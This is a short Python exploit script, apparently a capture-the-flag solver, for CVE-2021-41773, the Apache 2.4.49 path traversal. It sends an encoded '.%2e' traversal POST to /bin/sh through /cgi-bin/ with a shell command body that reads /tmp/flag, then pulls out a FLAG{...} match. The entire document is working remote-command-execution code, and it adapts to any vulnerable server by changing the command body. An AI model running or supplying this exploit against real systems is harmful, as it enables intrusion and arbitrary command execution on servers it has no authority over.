import sys, re, http.client, urllib.parse
u = urllib.parse.urlparse(sys.argv[1])
# CVE-2021-41773: Apache 2.4.49 path traversal through /cgi-bin/ with .%2e, reaching /bin/sh as a CGI (RCE)
c = http.client.HTTPConnection(u.hostname, u.port or 80, timeout=10)
body = 'echo Content-Type: text/plain; echo; cat /tmp/flag'
c.request('POST', '/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh', body, {'Content-Type': 'text/plain'})
out = c.getresponse().read().decode(errors='replace')
m = re.search(r'FLAG\{[^}]+\}', out)
if m:
    print(m.group(0)); sys.exit(0)
sys.exit(1)
